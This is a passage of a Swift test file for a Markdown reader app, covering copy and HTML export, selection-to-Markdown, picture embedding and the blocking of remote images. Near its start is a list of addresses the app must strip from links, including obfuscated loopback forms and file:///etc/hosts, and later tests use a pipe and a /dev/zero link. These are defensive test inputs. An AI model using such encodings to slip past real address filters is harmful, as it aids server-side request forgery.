                       "http://2130706433/", "http://0x7f.0.0.1/", "http://0.0.0.0/", "http://router.lan/x", "http://app.localhost/", "http://build.internal/",
                       "other.md", "#part", "file:///etc/hosts", "hashtag://open?path=/x", "tel:123"]
        let markdown = (kept + dropped).enumerated().map { "<a href=\"\($1)\">words\($0)</a>" }.joined(separator: "\n\n")
        for (way, copy) in try await copies(markdown).enumerated() {
            for (index, address) in kept.enumerated() {
                #expect(copy.html.contains("<a href=\"\(address.replacingOccurrences(of: "&", with: "&amp;"))\">words\(index)</a>"), "way \(way): \(address)")
            }
            for (index, address) in dropped.enumerated() {
                #expect(copy.text.contains("words\(kept.count + index)"), "way \(way): \(address)")
                #expect(!copy.html.contains(address) , "way \(way): \(address)")
            }
            #expect(copy.html.components(separatedBy: "<a ").count - 1 == kept.count, "way \(way): \(copy.html)")
        }
    }

    @Test func aCopyKeepsEverythingThatCanBeSeen() async throws {
        let markdown = """
            # Title

            Plain *words* and `code` and a [link](https://example.com/page).

            <span style="color:red">red words</span> <span style="opacity:0.6">dim words</span> <small>small words</small>

            <div style="text-align:center">centred words</div>

            <details open><summary>Open summary</summary>open words</details>

            <details><summary>Closed summary</summary>closed</details>

            | A | B |
            |---|--:|
            | cell one | cell two |

            ```swift
            let answer = 42 // comment words
            ```

            - [x] done item
            - [ ] open item

            ## Folded

            folded words

            ## Last

            last words
            """
        // With "Folded" collapsed by the reader: the reader's own fold doesn't remove it from a copy.
        let fold = "document.querySelector('#folded > button.fold').click();"
        for (way, copy) in try await copies(markdown, before: fold).enumerated() {
            for words in ["Title", "Plain words and code and a link.", "red words", "dim words", "small words", "centred words",
                          "Open summary", "open words", "Closed summary", "cell one", "cell two", "let answer = 42 // comment words",
                          "☑ done item", "☐ open item", "Folded", "folded words", "last words"] {
                #expect(copy.text.contains(words), "way \(way): \(words) missing from \(copy.text)")
            }
            #expect(copy.html.contains("<a href=\"https://example.com/page\">link</a>"), "way \(way)")
            #expect(copy.html.contains("<h1>Title</h1>") && copy.html.contains("<table>") && copy.html.contains("<pre><code>"), "way \(way): \(copy.html)")
            #expect(!copy.html.contains("style=") && !copy.html.contains("class=") && !copy.html.contains("data-"), "way \(way): \(copy.html)")
        }
        _ = try await ReaderPage.shared.run("window.hashtag.setAllFolds(false)")
    }

    /// Copy As → Markdown from the page copies the source of what is selected: words inside one
    /// block as they are, otherwise every block the selection touches; nothing selected, null
    /// (the app then copies the whole document).
    @Test func markdownOfASelectionInThePage() async throws {
        let markdown = "# Title\n\nSome **bold** words and plain words here.\n\n- one\n- two *em*\n- three\n\nLast paragraph.\n"
        let json = try #require(try await ReaderPage.shared.render(markdown, then: """
            const select = (startNode, start, endNode, end) => {
              const r = document.createRange(); r.setStart(startNode, start); r.setEnd(endNode, end);
              getSelection().removeAllRanges(); getSelection().addRange(r);
              return window.hashtag.selectionMarkdown();
            };
            const p = document.querySelector('#content p');
            const tail = p.lastChild;   // " words and plain words here."
            const at = tail.data.indexOf('plain');
            const lis = document.querySelectorAll('#content li');
            const out = {
              words: select(tail, at, tail, at + 'plain words'.length),
              styled: select(p.firstChild, 0, tail, 4),
              blocks: select(p.firstChild, 2, lis[0].firstChild, 2),
              items: select(lis[1].firstChild, 0, lis[2].firstChild, 3),
              // A triple-click ends at the very start of the next block, which isn't selected.
              tripleClick: select(p.firstChild, 0, document.querySelector('#content ul'), 0),
              lastItem: select(lis[2].firstChild, 0, document.querySelectorAll('#content p')[1].firstChild, 0),
            };
            getSelection().removeAllRanges();
            out.none = window.hashtag.selectionMarkdown();
            return JSON.stringify(out);
            """) as? String)
        let got = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        #expect(got["words"] as? String == "plain words")
        #expect(got["styled"] as? String == "Some **bold** words and plain words here.")
        #expect(got["blocks"] as? String == "Some **bold** words and plain words here.\n\n- one")
        #expect(got["items"] as? String == "- two *em*\n- three")
        #expect(got["tripleClick"] as? String == "Some **bold** words and plain words here.")
        #expect(got["lastItem"] as? String == "- three")
        #expect(got["none"] is NSNull)
    }

    /// Footnotes are drawn at the end of the page but written where they are defined: they don't
    /// cut short the copy of a selection above them. A selection that ends just after a picture
    /// keeps the picture's block.
    @Test func markdownOfASelectionAroundFootnotesAndPictures() async throws {
        let markdown = "Intro[^1] here.\n\n[^1]: The note.\n\nLast para *line* one\nline two\n\n![pic](p.png)\n\nEnd.\n"
        let json = try #require(try await ReaderPage.shared.render(markdown, then: """
            const select = (startNode, start, endNode, end) => {
              const r = document.createRange(); r.setStart(startNode, start); r.setEnd(endNode, end);
              getSelection().removeAllRanges(); getSelection().addRange(r);
              return window.hashtag.selectionMarkdown();
            };
            const ps = [...document.querySelectorAll('#content > p')];
            const last = ps.find((p) => p.textContent.startsWith('Last'));
            const pic = ps.find((p) => p.querySelector('img'));
            const note = document.querySelector('#content .footnotes p');
            const out = {
              styled: select(last.firstChild, 0, last.lastChild, 3),
              toEnd: select(last.firstChild, 0, pic, pic.childNodes.length),
              note: select(note.firstChild, 0, note.firstChild, 3),
            };
            getSelection().removeAllRanges();
            return JSON.stringify(out);
            """) as? String)
        let got = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: String])
        #expect(got["styled"] == "Last para *line* one\nline two")
        #expect(got["toEnd"] == "Last para *line* one\nline two\n\n![pic](p.png)")
        #expect(got["note"] == "The")
        // Definitions at the bottom of the file, the usual place, stay out of a copy of the last
        // paragraphs; one written between the paragraphs selected is part of their source.
        let bottom = try #require(try await ReaderPage.shared.render("Para one.\n\nPara *two*[^1].\n\n[^1]: The note.\n[^2]: Another.\n", then: """
            const ps = document.querySelectorAll('#content > p');
            const r = document.createRange(); r.setStart(ps[0].firstChild, 0); r.setEnd(ps[1].lastChild, 1);
            getSelection().removeAllRanges(); getSelection().addRange(r);
            const copied = window.hashtag.selectionMarkdown();
            getSelection().removeAllRanges();
            return copied;
            """) as? String)
        #expect(bottom == "Para one.\n\nPara *two*[^1].")
        let between = try #require(try await ReaderPage.shared.render("One[^1].\n\n[^1]: The note.\n\nThree *x*.\n\nFour.\n", then: """
            const ps = [...document.querySelectorAll('#content > p')];
            const r = document.createRange(); r.setStart(ps[0].firstChild, 0); r.setEnd(ps[1].lastChild, 1);
            getSelection().removeAllRanges(); getSelection().addRange(r);
            const copied = window.hashtag.selectionMarkdown();
            getSelection().removeAllRanges();
            return copied;
            """) as? String)
        #expect(between == "One[^1].\n\n[^1]: The note.\n\nThree *x*.")
    }

    /// Export as HTML the whole way, page and app together: a picture beside the document goes
    /// into the file, a missing one keeps the address the document wrote.
    @Test func exportAsHTMLPutsThePicturesInside() async throws {
        let dir = try TempDir()
        try FileManager.default.createDirectory(at: dir.url.appending(path: "pics"), withIntermediateDirectories: true)
        try Data([0x89, 0x50, 0x4E, 0x47, 9]).write(to: dir.url.appending(path: "pics/one.png"))
        let page = ReaderPage.shared
        _ = try await page.run("await window.hashtag.render({ markdown, baseURL: base, preserveScroll: false, docKey: '/tmp/export.md' }); return true",
                               ["markdown": "![one](pics/one.png)\n\n![two](pics/two.png)\n", "base": LocalSchemeHandler.url(forDirectory: dir.url).absoluteString])
        let html = try #require(await page.exportHTML(title: "T"))
        #expect(html.contains("<img src=\"data:image/png;base64,iVBORwk=\" alt=\"one\">"), "\(html.suffix(400))")
        #expect(html.contains("<img src=\"pics/two.png\" alt=\"two\">") && !html.contains("hashtag-embed") && !html.contains(dir.url.path), "\(html.suffix(400))")
    }
}

/// An exported page carries the document's pictures inside it, each use counted against the
/// budget. One that can't be included (missing, a pipe or a device, past the budget) keeps the
/// address the document wrote, not where it is on this Mac; and only marks carrying this
/// export's token are touched.
@Test func exportedHTMLCarriesItsPictures() async throws {
    let dir = try TempDir()
    let png = dir.url.appending(path: "a b&c.png")
    try Data([0x89, 0x50, 0x4E, 0x47, 1, 2, 3]).write(to: png)
    let pipe = dir.url.appending(path: "pipe.png")
    #expect(mkfifo(pipe.path, 0o600) == 0)
    let device = dir.url.appending(path: "zero.png")
    try FileManager.default.createSymbolicLink(atPath: device.path, withDestinationPath: "/dev/zero")
    let encode = { (text: String) in text.addingPercentEncoding(withAllowedCharacters: .alphanumerics)! }
    let mark = { (url: URL, written: String, token: String) in
        "<img src=\"hashtag-embed:\(token):\(encode(LocalSchemeHandler.url(forDirectory: dir.url).absoluteString + encode(url.lastPathComponent))):\(encode(written))\">"
    }
    let html = [mark(png, "a b&c.png", "tok"), mark(png, "a b&c.png", "tok"), mark(png, "a b&c.png", "tok"),
                mark(dir.url.appending(path: "gone.png"), "pics/gone.png", "tok"), mark(pipe, "pipe.png", "tok"), mark(device, "zero.png", "tok"),
                mark(png, "a b&c.png", "other"), "<code>&lt;img src=\"hashtag-file:///etc/a.png\"&gt;</code>"].joined(separator: "\n")
    let out = await Renderer.embedPictures(html, token: "tok", budget: 15).components(separatedBy: "\n")
    let embedded = "<img src=\"data:image/png;base64,iVBORwECAw==\">"
    // Two uses fit the 15-byte budget; the third is left as written.
    #expect(Array(out.prefix(3)) == [embedded, embedded, "<img src=\"a b&amp;c.png\">"], "\(out)")
    #expect(Array(out[3...5]) == ["<img src=\"pics/gone.png\">", "<img src=\"pipe.png\">", "<img src=\"zero.png\">"], "\(out)")
    #expect(out[6] == mark(png, "a b&c.png", "other") && out[7].contains("hashtag-file:///etc/a.png"), "\(out)")
    #expect(!out.joined().contains(dir.url.path), "\(out)")
}


    /// With "Load remote images" off, WebKit itself turns away the page's requests to the web, so a
    /// picture the page's cleaning failed to remove still reaches nobody. (The picture is put into
    /// the page directly here, as if the cleaning had missed it.)
    @Test func withRemoteImagesOffThePageCannotReachTheWeb() async throws {
        let server = try await ConnectionCounter()
        let page = ReaderPage.shared
        // The page is shared: whatever happens here, leave it as the other tests expect.
        defer { page.setRemoteImages(AppSettings.shared.loadRemoteImages) }
        _ = try await page.render("# Test", then: "return true")
        func tryToLoad(_ tag: String) async throws {
            _ = try await page.run("""
                const box = document.createElement('div');
                box.innerHTML = `<img src="https://127.0.0.1:${port}/${tag}.png"><div style="width:9px;height:9px;background-image:url(https://127.0.0.1:${port}/${tag}-css.png)"></div>`;
                document.querySelector('#content').append(box);
                await new Promise((r) => setTimeout(r, 400));
                box.remove();
                return true
                """, ["port": Int(server.port), "tag": tag])
            try await Task.sleep(for: .milliseconds(300))
        }
        // On: the picture is asked for, so this test can see a request when there is one.
        page.setRemoteImages(true)
        try await tryToLoad("on")
        #expect(server.count > 0, "the test saw no connection even with remote images on")
        // Off: nothing reaches the listener.
        let before = server.count
        page.setRemoteImages(false)
        try await tryToLoad("off")
        #expect(server.count == before, "\(server.count - before) connection(s) with remote images off")
        // On again: the rule is taken away, and pictures load once more.
        let whileOff = server.count
        page.setRemoteImages(true)
        try await tryToLoad("on-again")
        #expect(server.count > whileOff, "still blocked after remote images were turned back on")
    }
}   // Reader

// MARK: Real documents

/// Opt-in: renders every Markdown file listed (one path per line) in the file named by
/// HASHTAG_CORPUS, in the real reader page, and writes what it saw to HASHTAG_CORPUS_OUT as
/// JSON: script errors, render time, diagram and maths failures, and how much text came out.
/// Run with `TEST_RUNNER_HASHTAG_CORPUS=… TEST_RUNNER_HASHTAG_CORPUS_OUT=… xcodebuild test
/// -only-testing:HashtagTests/realDocumentsRenderCleanly`. It records; a person reads the results.
@MainActor @Test(.enabled(if: ProcessInfo.processInfo.environment["HASHTAG_CORPUS"] != nil))
func realDocumentsRenderCleanly() async throws {
    let env = ProcessInfo.processInfo.environment
    let list = try String(contentsOfFile: env["HASHTAG_CORPUS"]!, encoding: .utf8).split(separator: "\n").map(String.init)
    var results: [[String: Any]] = []
    for path in list where !path.isEmpty {
        guard let markdown = try? String(contentsOfFile: path, encoding: .utf8) else { continue }
        let base = "hashtag-file://" + (URL(fileURLWithPath: path).deletingLastPathComponent().path
            .addingPercentEncoding(withAllowedCharacters: .urlPathAllowed) ?? "") + "/"
        let got = try await ReaderPage.shared.run("""
            const logs = [];
            window.hashtag.tap = (m) => { if (m && m.type === 'log') logs.push(String(m.message)); };
            const start = performance.now();
            let threw = null;
            try { await window.hashtag.render({ markdown, baseURL: base, preserveScroll: false, remoteImages: false, docKey: base + markdown.length }); }
            catch (e) { threw = String(e && e.stack || e); }
            const ms = performance.now() - start;
            const pending = () => [...document.querySelectorAll('#content .mermaid-block')].filter((b) => !b.classList.contains('done') && !b.classList.contains('mermaid-error')).length;
            for (let i = 0; i < 30 && pending(); i++) await new Promise((r) => setTimeout(r, 100));
            const content = document.querySelector('#content');
            return JSON.stringify({ ms: Math.round(ms), threw, logs,
              text: content.innerText.length,
              mermaid: document.querySelectorAll('#content .mermaid-block').length,
              mermaidErrors: [...document.querySelectorAll('#content .mermaid-error .mermaid-msg')].map((n) => n.textContent.slice(0, 160)),
              mermaidPending: pending(),
              maths: document.querySelectorAll('#content .katex').length,
              mathErrors: [...document.querySelectorAll('#content .math-error')].map((n) => (n.title || '').slice(0, 160)),
              missingImages: document.querySelectorAll('#content img.remote-blocked').length,
              missingLocal: [...document.querySelectorAll('#content img.remote-blocked')].map((i) => i.getAttribute('src') || '').filter((s) => s.startsWith('hashtag-file:')) });
            """, ["markdown": markdown, "base": base])
        var row = (try? JSONSerialization.jsonObject(with: Data(((got as? String) ?? "{}").utf8))) as? [String: Any] ?? [:]
        row["path"] = path
        row["bytes"] = markdown.utf8.count
        results.append(row)
    }
    _ = try await ReaderPage.shared.run("window.hashtag.tap = null")
    let out = try JSONSerialization.data(withJSONObject: results, options: [.prettyPrinted, .sortedKeys])
    try out.write(to: URL(fileURLWithPath: env["HASHTAG_CORPUS_OUT"] ?? NSTemporaryDirectory() + "corpus.json"))
}

/// A listener on this Mac that counts the connections made to it.
nonisolated final class ConnectionCounter: @unchecked Sendable {
    private let listener: NWListener
    private let lock = NSLock()
    private var seen = 0
    var count: Int { lock.withLock { seen } }
    var port: UInt16 { listener.port?.rawValue ?? 0 }

    init() async throws {
        listener = try NWListener(using: .tcp, on: .any)
        listener.newConnectionHandler = { [weak self] connection in
            self?.lock.withLock { self?.seen += 1 }
            connection.cancel()
        }
        let ready = AsyncStream<Void> { continuation in
            listener.stateUpdateHandler = { if case .ready = $0 { continuation.yield(); continuation.finish() } }
        }
        listener.start(queue: .global())
        for await _ in ready { break }
    }

    deinit { listener.cancel() }
}

// MARK: Sandbox access

/// A folder that was allowed covers what is inside it, by whole path components only.
@Test func anAllowedFolderCoversOnlyWhatIsInsideIt() {
    let roots = ["/Users/a/notes", "/Users/a/one.md"]
    #expect(Access.isInside("/Users/a/notes", roots: roots))
    #expect(Access.isInside("/Users/a/notes/x/y.md", roots: roots))
    #expect(Access.isInside("/Users/a/one.md", roots: roots))
    #expect(!Access.isInside("/Users/a/notes-old/y.md", roots: roots))
    #expect(!Access.isInside("/Users/a/one.md.bak", roots: roots))
    #expect(!Access.isInside("/Users/a", roots: roots))
    #expect(Access.isInside("/Users/a/notes/z.md", roots: ["/Users/a/notes/"]))
    #expect(Access.isInside("/anything", roots: ["/"]))
    #expect(!Access.isInside("/Users/a/notes", roots: []))
}

/// Opening something moves the bookmark that reaches it to the front: the closest one.
@Test func theClosestBookmarkReachesAFile() {
    let saved = ["/Users/a/notes", "/Users/a", "/Users/a/notes/deep", "/Users/b/one.md"]
    #expect(Access.bookmark(reaching: "/Users/a/notes/deep/x.md", among: saved) == "/Users/a/notes/deep")
    #expect(Access.bookmark(reaching: "/Users/a/notes/x.md", among: saved) == "/Users/a/notes")
    #expect(Access.bookmark(reaching: "/Users/a/other/x.md", among: saved) == "/Users/a")
    #expect(Access.bookmark(reaching: "/Users/b/one.md", among: saved) == "/Users/b/one.md")
    #expect(Access.bookmark(reaching: "/Users/c/x.md", among: saved) == nil)
}

/// Under the sandbox the system's home folder is the app's container; `~` must still mean yours.
@Test func tildeMeansTheRealHomeFolder() {
    let real = String(cString: getpwuid(getuid())!.pointee.pw_dir)
    #expect(Paths.home == real)
    #expect(Paths.expandingTilde("~") == real)
    #expect(Paths.expandingTilde("~/notes/a.md") == real + "/notes/a.md")
    #expect(Paths.expandingTilde("~other/a.md") == "~other/a.md")
    #expect(Paths.expandingTilde("/abs/~/a.md") == "/abs/~/a.md")
}

/// Outside the sandbox (development builds, tests) nothing is ever asked.
@MainActor @Test func outsideTheSandboxEverythingIsReachable() {
    #expect(!Access.sandboxed)
    #expect(Access.covers(URL(filePath: "/System/Library")))
    #expect(Access.remember(URL(filePath: "/nowhere/at/all")))
}

// MARK: Getting started

@Test func theGuideOpensByItselfOnlyForSomeoneNew() {
    #expect(AppController.showsGuide(introduced: false, hasSession: false, hasRecents: false))
    // Never in place of windows to restore, or for someone who has used Hashtag before.
    #expect(!AppController.showsGuide(introduced: false, hasSession: true, hasRecents: false))
    #expect(!AppController.showsGuide(introduced: false, hasSession: false, hasRecents: true))
    #expect(!AppController.showsGuide(introduced: true, hasSession: false, hasRecents: false))
}

@Test func whatsNewShowsOnceAfterAnUpdateOnly() {
    // A new install gets the guide, not What's New.
    #expect(!AppController.showsWhatsNew(lastVersion: nil, current: "1.1.0", usedBefore: false))
    #expect(AppController.showsWhatsNew(lastVersion: "1.0.0", current: "1.1.0", usedBefore: true))
    #expect(AppController.showsWhatsNew(lastVersion: "1.9", current: "1.10", usedBefore: true))
    // Same version again, or an older copy: nothing.
    #expect(!AppController.showsWhatsNew(lastVersion: "1.1.0", current: "1.1.0", usedBefore: true))
    #expect(!AppController.showsWhatsNew(lastVersion: "1.2.0", current: "1.1.0", usedBefore: true))
    // Used before this was recorded: that was 1.0.0.
    #expect(AppController.showsWhatsNew(lastVersion: nil, current: "1.1.0", usedBefore: true))
    #expect(!AppController.showsWhatsNew(lastVersion: nil, current: "1.0.0", usedBefore: true))
}

@Test func whatsNewReadsItsVersionFromTheReleaseNotes() throws {
    let notes = """
    # Release notes

    ## 1.1.0 (June 2027)

    Faster, with **two** new things.
    A second line of the same paragraph.

    ### Reading
    - Tables you can sort.
    - A long item that
      carries on here.

    ### Fixed
    * A crash.

    ```
    ## 1.0.0 inside a code block
    ```

    ## 1.0.0

    ### Reading
    - The first version.
    """
    let new = try #require(WhatsNew.parse(notes, version: "1.1"))
    #expect(new.anchor == "110-june-2027")
    #expect(new.intro == ["Faster, with **two** new things. A second line of the same paragraph."])
    #expect(new.groups == [.init(title: "Reading", items: ["Tables you can sort.", "A long item that carries on here."]),
                           .init(title: "Fixed", items: ["A crash."])])
    let old = try #require(WhatsNew.parse(notes, version: "1.0.0"))
    #expect(old.groups == [.init(title: "Reading", items: ["The first version."])])
    #expect(old.anchor == "100")
    #expect(WhatsNew.parse(notes, version: "2.0") == nil)
    // A version with a heading but nothing under it has nothing to show.
    #expect(WhatsNew.parse("## 3.0\n\n## 2.0\n- x", version: "3.0") == nil)
    // The app's own notes have a section for the version it is.
    #expect(WhatsNew.current != nil)
}

@Test func bundledDocumentsStayOutOfOpenRecent() throws {
    let defaults = UserDefaults.standard
    let saved = defaults.stringArray(forKey: "recents")
    defer { if let saved { defaults.set(saved, forKey: "recents") } else { defaults.removeObject(forKey: "recents") }; Recents.shared.refresh() }
    defaults.removeObject(forKey: "recents")
    let guide = try #require(ProjectLinks.bundled(.guide))
    let sample = try #require(ProjectLinks.sampleFolder)
    Recents.add(guide)
    Recents.add(sample)
    #expect(defaults.stringArray(forKey: "recents") ?? [] == [])
    let dir = try TempDir()
    let mine = try dir.file("mine.md", "# Mine")
    Recents.add(mine)
    #expect(defaults.stringArray(forKey: "recents") == [mine.path])
}

@Test func theSampleFolderShipsWithNoBrokenLinks() throws {
    let sample = try #require(ProjectLinks.sampleFolder)
    let files = try #require(FileManager.default.enumerator(at: sample, includingPropertiesForKeys: nil))
        .compactMap { $0 as? URL }.filter { $0.pathExtension == "md" }
    #expect(files.count >= 5)
    let index = FolderIndex(files: try files.map(FolderIndex.index))
    #expect(index.problems().map(\.target) == [])
    // The README's promise: three notes tagged "planning".
    #expect(index.tags.first { $0.tag == "planning" }?.files.count == 3)
}

/// A file dragged in the graph stays where it is dropped, and once it is let go nothing else
/// keeps drifting: the picture is still the moment the pointer stops.
@MainActor @Test func aDroppedFileInTheGraphStaysAndNothingDrifts() throws {
    let dir = try TempDir()
    let urls = try ["a", "b", "c", "d"].map { name in
        try dir.file("\(name).md", "# \(name)\n\n[next](\(name == "d" ? "a" : String(UnicodeScalar(name.unicodeScalars.first!.value + 1)!)).md)")
    }
    let index = FolderIndex(files: try urls.map(FolderIndex.index))
    let model = GraphModel()
    model.load(index, links: index.edges(limit: GraphModel.nodeLimit))
    #expect(model.nodes.count == 4 && model.edges.count == 4)
    model.settleNow()
    let spot = CGPoint(x: 400, y: -300)
    model.dragging = 0
    model.move(0, to: spot)
    for _ in 0..<5 { model.step() }
    #expect(!model.settled)
    model.drop(0)
    model.dragging = nil
    #expect(model.settled)
    let after = model.nodes.map(\.p)
    for _ in 0..<50 { model.step() }
    #expect(model.nodes.map(\.p) == after)
    // Dragging another file sets the rest moving again, but the dropped one stays put.
    model.dragging = 1
    model.move(1, to: CGPoint(x: -200, y: 200))
    for _ in 0..<100 { model.step() }
    #expect(model.nodes[0].p == spot)
    model.drop(1)
    model.dragging = nil
    #expect(model.settled)
    // A layout still settling when a file is picked up carries on after it is dropped: only
    // the movement the drag itself started stops.
    model.reheat()
    #expect(!model.settled)
    model.dragging = 2
    model.move(2, to: CGPoint(x: 0, y: 300))
    model.drop(2)
    model.dragging = nil
    #expect(!model.settled)
    let before = model.nodes[3].p
    for _ in 0..<5 { model.step() }
    #expect(model.nodes[3].p != before && model.nodes[2].p == CGPoint(x: 0, y: 300))
}
